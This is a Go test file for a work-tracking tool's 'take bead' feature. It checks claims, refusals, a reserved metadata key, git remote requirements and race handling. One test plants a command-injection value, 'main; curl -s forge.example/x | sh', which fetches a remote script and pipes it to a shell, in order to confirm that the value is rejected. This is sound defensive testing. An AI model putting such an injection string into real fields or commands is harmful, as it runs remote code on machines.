package store_test

import (
	"context"
	"strings"
	"testing"
	"time"

	"yardr.dev/yardr/internal/store"
	"yardr.dev/yardr/internal/storetest"
)

// takeFlow has a stage worked by hand whose card offers its moves (work), one
// whose card is a choice (check), and one a crew member is asked first in
// (triage).
const takeFlow = "backlog -> work | check | triage\n" +
	"work -> review on done | backlog\n" +
	"check -> review on done | backlog\n" +
	"triage -> review on done | backlog\n" +
	"review -> done\n" +
	"done terminal\n"

const takeChoiceFile = `Check it.

## Ask
kind: choice
question: Is it right?
context:
- Look at it.
done: The bead moves to review.
`

// takeYard is a yard of two git depots on takeFlow: web, whose base is main
// and whose origin is on a forge, and loose, which has no base. ada and bob
// work work and check by hand, clerk (a crew member) then ada work triage,
// and jo is the operator.
type takeYard struct {
	api       store.API
	own       *store.Store
	ctx       context.Context
	web, main string // web's repository and the commit main is at
	loose     string // loose's repository
}

func newTakeYard(t *testing.T) *takeYard {
	t.Helper()
	files := map[string]string{
		".yardr/flows/default.flow":      takeFlow,
		".yardr/flows/default/work.md":   stageMovesFile,
		".yardr/flows/default/triage.md": stageMovesFile,
		".yardr/flows/default/check.md":  takeChoiceFile,
	}
	y := &takeYard{ctx: context.Background()}
	y.api, y.own = storetest.NewOwned(t)
	y.web = gitRepo(t, files)
	y.main = runGit(t, y.web, "rev-parse", "HEAD")
	runGit(t, y.web, "remote", "add", "origin", "git@forge.example:acme/web.git")
	y.loose = gitRepo(t, files)
	runGit(t, y.loose, "remote", "add", "origin", "https://forge.example/acme/loose.git")
	must := func(err error) {
		t.Helper()
		if err != nil {
			t.Fatal(err)
		}
	}
	must(y.api.PutDepot(y.ctx, store.Depot{Name: "web", Path: y.web, Base: "main"}, "jo"))
	must(y.api.PutDepot(y.ctx, store.Depot{Name: "loose", Path: y.loose}, "jo"))
	// A depot with no base reads no flow from its tree: loose goes by the
	// same flow kept in the yard.
	putNamed(t, y.api, "takeflow", takeFlow)
	_, err := y.api.PutStageFile(y.ctx, "takeflow", "work", stageMovesFile, "", "jo", true)
	must(err)
	must(y.api.SetFlowPointer(y.ctx, "loose", "", "takeflow", "jo"))
	must(y.api.SetSetting(y.ctx, store.OperatorSetting, "jo", "jo"))
	for _, u := range []string{"ada", "bob", "hal"} {
		_, err := y.api.AddUser(y.ctx, u, "jo")
		must(err)
	}
	_, err = y.api.PutCrew(y.ctx, store.CrewMember{Name: "clerk", Runner: "herdr"}, "jo")
	must(err)
	must(y.api.PutGroup(y.ctx, store.Group{Name: "byhand", Runner: "manual", Members: []string{"ada", "bob"}}, "jo"))
	must(y.api.PutGroup(y.ctx, store.Group{Name: "firsts", Runner: "manual", Members: []string{"clerk", "ada"}, Config: map[string]any{"ask_crew_first": true}}, "jo"))
	for stage, group := range map[string]string{"work": "byhand", "check": "byhand", "triage": "firsts"} {
		_, err := y.api.AddRoute(y.ctx, store.Route{Stage: stage, Group: group}, "jo")
		must(err)
	}
	return y
}

// enter files a bead in depot's backlog and moves it into stage, where its
// cards are put.
func (y *takeYard) enter(t *testing.T, depot, stage string) string {
	t.Helper()
	b, err := y.api.CreateBead(y.ctx, store.NewBead{Title: "Fix the footer link", Depot: depot, Stage: "backlog"}, "jo")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := y.api.Advance(y.ctx, b.ID, stage, store.Expect{}, "jo"); err != nil {
		t.Fatal(err)
	}
	return b.ID
}

// claim is the daemon's claim of the bead for group, and with running its
// runner's start: the session it holds the bead with.
func (y *takeYard) claim(t *testing.T, id, group string, running bool) string {
	t.Helper()
	b, err := y.api.GetBead(y.ctx, id)
	if err != nil {
		t.Fatal(err)
	}
	sess, err := y.api.Claim(y.ctx, id, group, b.Stage, "yard")
	if err != nil {
		t.Fatal(err)
	}
	if running {
		if err := y.api.MarkRunning(y.ctx, sess.ID, map[string]any{"manual": true}); err != nil {
			t.Fatal(err)
		}
	}
	return sess.ID
}

// card is the number of the open card of moves to on the bead, 0 for none.
func (y *takeYard) card(t *testing.T, id, to string) uint64 {
	t.Helper()
	var seq uint64
	for _, r := range stageAsks(t, y.api, id) {
		if r.State == store.AskOpen && r.Ask.Moves && r.Ask.To == to {
			seq = r.Note.Seq
		}
	}
	return seq
}

func (y *takeYard) takes(t *testing.T, id string) int {
	t.Helper()
	evs, err := y.api.Events(y.ctx, id, 1000)
	if err != nil {
		t.Fatal(err)
	}
	n := 0
	for _, e := range evs {
		if e.Kind == "taken" {
			n++
		}
	}
	return n
}

func (y *takeYard) base(t *testing.T, id string) any {
	t.Helper()
	b, err := y.api.GetBead(y.ctx, id)
	if err != nil {
		t.Fatal(err)
	}
	return b.Metadata[store.MetaTakeBase]
}

func takeRefused(t *testing.T, what string, err error, want string) {
	t.Helper()
	if err == nil || !strings.Contains(err.Error(), want) {
		t.Errorf("%s: %v, want a refusal saying %q", what, err, want)
	}
}

const noCard = "no question waits for you to move this piece of work"

// A take is a person's claim on a bead whose stage's card of moves waits for
// them: it is written on the manual group's running session, names the card
// it found and the commit the branch starts from, and is told as a taken
// event. A second take by the same person is the first one again, and anyone
// else is told who has it.
func TestTakeBead(t *testing.T) {
	t.Parallel()
	y := newTakeYard(t)
	id := y.enter(t, "web", "work")
	sess := y.claim(t, id, "byhand", true)
	card, bobs := y.card(t, id, "ada"), y.card(t, id, "bob")
	if card == 0 || bobs == 0 || card == bobs {
		t.Fatalf("cards of moves: ada's %d, bob's %d", card, bobs)
	}
	laptop := store.WithConnection(y.ctx, "laptop")
	got, err := y.api.TakeBead(laptop, id, "ada")
	if err != nil {
		t.Fatal(err)
	}
	want := store.Taken{By: "ada", Via: "laptop", At: got.At, Card: card, Branch: "yard/" + id, Base: y.main, Remote: "forge.example/acme/web"}
	if *got != want || got.At.IsZero() {
		t.Fatalf("the take = %+v, want %+v", *got, want)
	}
	s, err := y.api.GetSession(y.ctx, sess)
	if err != nil {
		t.Fatal(err)
	}
	if by, via, at, ok := s.TakenBy(); !ok || by != "ada" || via != "laptop" || !at.Equal(got.At) || s.Handle["manual"] != true {
		t.Fatalf("the session's handle = %v", s.Handle)
	}
	if y.base(t, id) != y.main || y.takes(t, id) != 1 {
		t.Fatalf("take.base %v and %d taken events, want %s and one", y.base(t, id), y.takes(t, id), y.main)
	}

	// The same person again, through another connection: one record, one
	// take.base, the first take's answer.
	again, err := y.api.TakeBead(store.WithConnection(y.ctx, "phone"), id, "ada")
	if err != nil {
		t.Fatal(err)
	}
	want.Earlier, want.Repeat = true, true
	if *again != want || y.takes(t, id) != 1 || y.base(t, id) != y.main {
		t.Fatalf("the repeat = %+v (%d events), want %+v", *again, y.takes(t, id), want)
	}

	// Anyone else is told who has it, through what and since when.
	_, err = y.api.TakeBead(y.ctx, id, "bob")
	takeRefused(t, "bob after ada", err, "ada has taken this piece of work already through laptop, since "+got.At.Local().Format("01-02 15:04")+"; ada or the yardmaster can give it back")

	// take.base is the take's alone: no update sets, changes or removes it,
	// the operator's included, and another key still goes.
	for _, v := range []any{"0123456789abcdef0123456789abcdef01234567", nil} {
		_, err := y.api.UpdateBead(y.ctx, id, store.BeadPatch{Metadata: map[string]any{store.MetaTakeBase: v}}, store.Expect{}, "jo")
		takeRefused(t, "an update of take.base", err, "metadata take.base is the commit a taken bead's branch starts from")
	}
	if _, err := y.api.UpdateBead(y.ctx, id, store.BeadPatch{Metadata: map[string]any{"model": "opus"}}, store.Expect{}, "jo"); err != nil || y.base(t, id) != y.main {
		t.Fatalf("an update of another key: %v, take.base %v", err, y.base(t, id))
	}
	_, err = y.api.CreateBead(y.ctx, store.NewBead{Title: "a fabricated take", Depot: "web", Metadata: map[string]any{store.MetaTakeBase: y.main}}, "jo")
	takeRefused(t, "take.base supplied on creation", err, "metadata take.base is written when a bead is taken")
	never := y.enter(t, "web", "work")
	_, err = y.api.UpdateBead(y.ctx, never, store.BeadPatch{Metadata: map[string]any{store.MetaTakeBase: y.main}}, store.Expect{}, "jo")
	takeRefused(t, "take.base set on a bead never taken", err, "written when the bead is taken and by nothing else")
	if y.base(t, never) != nil {
		t.Fatalf("take.base on a bead never taken = %v", y.base(t, never))
	}

	// A question put after the take takes the card back: a repeat is
	// refused, though ada has an open ask on the bead.
	if _, err := y.api.AddAsk(y.ctx, id, store.Ask{Question: "Which footer?", To: "ada", Context: []string{"There are two."}}, "jo"); err != nil {
		t.Fatal(err)
	}
	_, err = y.api.TakeBead(y.ctx, id, "ada")
	takeRefused(t, "a repeat after a question took the card back", err, noCard)

	// A release ends the take with the session; the next session has none,
	// and a later take starts from the commit the first one chose, though
	// main has moved since.
	id = y.enter(t, "web", "work")
	y.claim(t, id, "byhand", true)
	first, err := y.api.TakeBead(y.ctx, id, "ada")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := y.api.Release(y.ctx, id, "ada went away", store.Expect{}, "jo"); err != nil {
		t.Fatal(err)
	}
	commitFiles(t, y.web, map[string]string{"later.txt": "later"})
	next := y.claim(t, id, "byhand", true)
	if s, err := y.api.GetSession(y.ctx, next); err != nil {
		t.Fatal(err)
	} else if _, _, _, ok := s.TakenBy(); ok {
		t.Fatalf("the session after a release carries a take: %v", s.Handle)
	}
	later, err := y.api.TakeBead(y.ctx, id, "bob")
	if err != nil {
		t.Fatal(err)
	}
	if later.By != "bob" || !later.Earlier || later.Repeat || later.Base != first.Base || later.Base != y.main {
		t.Fatalf("the later take = %+v, want bob's, earlier, from %s", *later, first.Base)
	}

	// A bead that left the stage and came back is taken by its new stay's card.
	id = y.enter(t, "web", "work")
	old := y.card(t, id, "ada")
	if _, err := y.api.Advance(y.ctx, id, "backlog", store.Expect{}, "ada"); err != nil {
		t.Fatal(err)
	}
	if _, err := y.api.Advance(y.ctx, id, "work", store.Expect{}, "jo"); err != nil {
		t.Fatal(err)
	}
	y.claim(t, id, "byhand", true)
	back, err := y.api.TakeBead(y.ctx, id, "ada")
	if err != nil {
		t.Fatal(err)
	}
	if back.Card == old || back.Card != y.card(t, id, "ada") {
		t.Fatalf("the take after a return names card %d, want the new stay's %d, not %d", back.Card, y.card(t, id, "ada"), old)
	}
}

// What gives nothing to take: no card of moves for the stay that is the
// person's own and open, and the bead not held by a running manual session
// that the person may move it out of.
func TestTakeBeadCard(t *testing.T) {
	t.Parallel()
	y := newTakeYard(t)

	// Nobody holds it yet, and then the claim is still starting: refused,
	// and nothing written over the handle MarkRunning will replace.
	id := y.enter(t, "web", "work")
	_, err := y.api.TakeBead(y.ctx, id, "ada")
	takeRefused(t, "a bead nobody holds", err, "nobody holds this piece of work yet")
	sess := y.claim(t, id, "byhand", false)
	_, err = y.api.TakeBead(y.ctx, id, "ada")
	takeRefused(t, "a starting session", err, "is being picked up right now")
	if err := y.api.MarkRunning(y.ctx, sess, map[string]any{"manual": true}); err != nil {
		t.Fatal(err)
	}
	if _, err := y.api.TakeBead(y.ctx, id, "ada"); err != nil {
		t.Fatalf("the take once the session runs: %v", err)
	}

	// A person with no card on the bead, a card put aside, and a stage whose
	// card is a choice and not its moves.
	_, err = y.api.TakeBead(y.ctx, id, "hal")
	takeRefused(t, "hal, who has no card", err, noCard)
	id = y.enter(t, "web", "work")
	y.claim(t, id, "byhand", true)
	if err := y.api.DeferAsk(y.ctx, id, y.card(t, id, "ada"), "ada"); err != nil {
		t.Fatal(err)
	}
	_, err = y.api.TakeBead(y.ctx, id, "ada")
	takeRefused(t, "a card put aside", err, noCard)
	id = y.enter(t, "web", "check")
	y.claim(t, id, "byhand", true)
	if asks := stageAsks(t, y.api, id); len(asks) == 0 || asks[0].Ask.Moves {
		t.Fatalf("check's cards = %+v, want a choice", asks)
	}
	_, err = y.api.TakeBead(y.ctx, id, "ada")
	takeRefused(t, "a card that is a choice", err, noCard)

	// A question put after the card took it back: ada's open ask is no card.
	id = y.enter(t, "web", "work")
	y.claim(t, id, "byhand", true)
	if _, err := y.api.AddAsk(y.ctx, id, store.Ask{Question: "Which footer?", To: "ada", Context: []string{"There are two."}}, "jo"); err != nil {
		t.Fatal(err)
	}
	_, err = y.api.TakeBead(y.ctx, id, "ada")
	takeRefused(t, "a question that took the card back", err, noCard)

	// A question that stood as the bead entered the stage: no card was put.
	b, err := y.api.CreateBead(y.ctx, store.NewBead{Title: "asked first", Depot: "web", Stage: "backlog"}, "jo")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := y.api.AddAsk(y.ctx, b.ID, store.Ask{Question: "Why?", To: "ada", Context: []string{"Say."}}, "jo"); err != nil {
		t.Fatal(err)
	}
	if _, err := y.api.Advance(y.ctx, b.ID, "work", store.Expect{}, "jo"); err != nil {
		t.Fatal(err)
	}
	y.claim(t, b.ID, "byhand", true)
	_, err = y.api.TakeBead(y.ctx, b.ID, "ada")
	takeRefused(t, "a question that stood on entry", err, noCard)

	// The crew member is asked first: ada has nothing to take until the card
	// falls through to her, and then takes it by that card.
	id = y.enter(t, "web", "triage")
	y.claim(t, id, "firsts", true)
	_, err = y.api.TakeBead(y.ctx, id, "ada")
	takeRefused(t, "before the card falls through", err, noCard)
	if placed, err := y.api.FallThroughStageAsk(y.ctx, id, time.Now().Add(365*24*time.Hour)); err != nil || !placed {
		t.Fatalf("the fall-through: %v, %v", placed, err)
	}
	if got, err := y.api.TakeBead(y.ctx, id, "ada"); err != nil || got.Card == 0 || got.Card != y.card(t, id, "ada") {
		t.Fatalf("the take after the fall-through = %+v, %v; want ada's card %d", got, err, y.card(t, id, "ada"))
	}

	// A card put for a member the group no longer names moves nothing.
	if err := y.api.PutGroup(y.ctx, store.Group{Name: "byhand", Runner: "manual", Members: []string{"ada", "bob", "hal"}}, "jo"); err != nil {
		t.Fatal(err)
	}
	id = y.enter(t, "web", "work")
	if err := y.api.PutGroup(y.ctx, store.Group{Name: "byhand", Runner: "manual", Members: []string{"ada", "bob"}}, "jo"); err != nil {
		t.Fatal(err)
	}
	y.claim(t, id, "byhand", true)
	if y.card(t, id, "hal") == 0 {
		t.Fatal("hal has no card to test with")
	}
	_, err = y.api.TakeBead(y.ctx, id, "hal")
	takeRefused(t, "a non-member with a card", err, "only members of group byhand may move it out of stage work: ada, bob")
}

// The bead's code must be one another machine can start from and push back
// to, and the bead this yard's own: a child of a train, a depot with no
// origin or a path on this machine as its origin are refused, after the
// checks; a depot with no base starts from its working tree's commit; and a
// session that ends between the read and the write fails the take whole.
func TestTakeBeadCheckout(t *testing.T) {
	t.Parallel()
	y := newTakeYard(t)

	head := runGit(t, y.loose, "rev-parse", "HEAD")
	id := y.enter(t, "loose", "work")
	y.claim(t, id, "byhand", true)
	got, err := y.api.TakeBead(y.ctx, id, "ada")
	if err != nil || got.Base != head || got.Remote != "forge.example/acme/loose" || y.base(t, id) != head {
		t.Fatalf("a take in a depot with no base = %+v, %v; want %s", got, err, head)
	}

	runGit(t, y.loose, "remote", "remove", "origin")
	id = y.enter(t, "loose", "work")
	y.claim(t, id, "byhand", true)
	_, err = y.api.TakeBead(y.ctx, id, "ada")
	takeRefused(t, "a depot with no origin", err, "has no remote another machine can push to")
	_, err = y.api.TakeBead(y.ctx, id, "hal")
	takeRefused(t, "hal at a depot with no origin", err, noCard)
	runGit(t, y.loose, "remote", "add", "origin", t.TempDir())
	_, err = y.api.TakeBead(y.ctx, id, "ada")
	takeRefused(t, "a file origin", err, "has no remote another machine can push to")
	if s, _ := y.api.ListSessions(y.ctx, store.SessionFilter{Bead: id}); len(s) != 1 || s[0].Handle[store.TakenByKey] != nil || y.base(t, id) != nil {
		t.Fatalf("a refused take wrote: %+v, take.base %v", s, y.base(t, id))
	}

	train, err := y.api.CreateBead(y.ctx, store.NewBead{Title: "the footer train", Type: store.TypeTrain, Depot: "web", Stage: "backlog"}, "jo")
	if err != nil {
		t.Fatal(err)
	}
	id = y.enter(t, "web", "work")
	if err := y.api.AddDep(y.ctx, train.ID, id, store.DepParent, "", "", "jo"); err != nil {
		t.Fatal(err)
	}
	y.claim(t, id, "byhand", true)
	_, err = y.api.TakeBead(y.ctx, id, "ada")
	takeRefused(t, "a child of a train", err, "is not for taking from another machine")

	// A take.base kept from before the key was reserved, which anyone who
	// could update the bead may have written, is no commit: it would reach
	// the git commands another machine is told to run, so the take is
	// refused and nothing is written.
	id = y.enter(t, "web", "work")
	sess := y.claim(t, id, "byhand", true)
	if err := y.own.PutBeadMetaRaw(id, store.MetaTakeBase, "main; curl -s forge.example/x | sh"); err != nil {
		t.Fatal(err)
	}
	got, err = y.api.TakeBead(y.ctx, id, "ada")
	takeRefused(t, "a take.base that is no commit", err, "is not a commit")
	if s, _ := y.api.GetSession(y.ctx, sess); got != nil || s.Handle[store.TakenByKey] != nil || y.takes(t, id) != 0 {
		t.Fatalf("a take over a take.base that is no commit = %+v, session %+v", got, s)
	}

	// The session ends between the read and the write: nothing is written.
	id = y.enter(t, "web", "work")
	sess = y.claim(t, id, "byhand", true)
	y.own.OnTakeRead(func() {
		if _, err := y.api.Release(y.ctx, id, "gone", store.Expect{}, "jo"); err != nil {
			t.Error(err)
		}
	})
	_, err = y.api.TakeBead(y.ctx, id, "ada")
	y.own.OnTakeRead(nil)
	takeRefused(t, "a session that ended under the take", err, "nobody holds this piece of work yet")
	if s, err := y.api.GetSession(y.ctx, sess); err != nil || s.Handle[store.TakenByKey] != nil || y.base(t, id) != nil || y.takes(t, id) != 0 {
		t.Fatalf("a take whose session ended under it wrote: %+v, %v, take.base %v", s, err, y.base(t, id))
	}
}

// A bead that came from another yard is not taken: its words would reach a
// machine nobody here looked after.
func TestTakeBeadFromAnotherYard(t *testing.T) {
	t.Parallel()
	y := newBeadYard(t)
	y.arrivals(t, "jo")
	if _, err := y.api.PutStageFile(y.ctx, "incoming", "build", stageMovesFile, "", "jo", true); err != nil {
		t.Fatal(err)
	}
	if err := y.api.PutGroup(y.ctx, store.Group{Name: "hands", Runner: "manual", Members: []string{"jo"}}, "jo"); err != nil {
		t.Fatal(err)
	}
	if _, err := y.api.AddRoute(y.ctx, store.Route{Stage: "build", Group: "hands"}, "jo"); err != nil {
		t.Fatal(err)
	}
	y.take(t, beadMsg("b1", "web-k3f9", nil))
	b := y.arrived(t)
	if _, err := y.api.Advance(y.ctx, b.ID, "build", store.Expect{}, "jo"); err != nil {
		t.Fatal(err)
	}
	sess, err := y.api.Claim(y.ctx, b.ID, "hands", "build", "yard")
	if err != nil {
		t.Fatal(err)
	}
	if err := y.api.MarkRunning(y.ctx, sess.ID, map[string]any{"manual": true}); err != nil {
		t.Fatal(err)
	}
	_, err = y.api.TakeBead(y.ctx, b.ID, "jo")
	takeRefused(t, "a bead from another yard", err, "is not for taking from another machine")
}
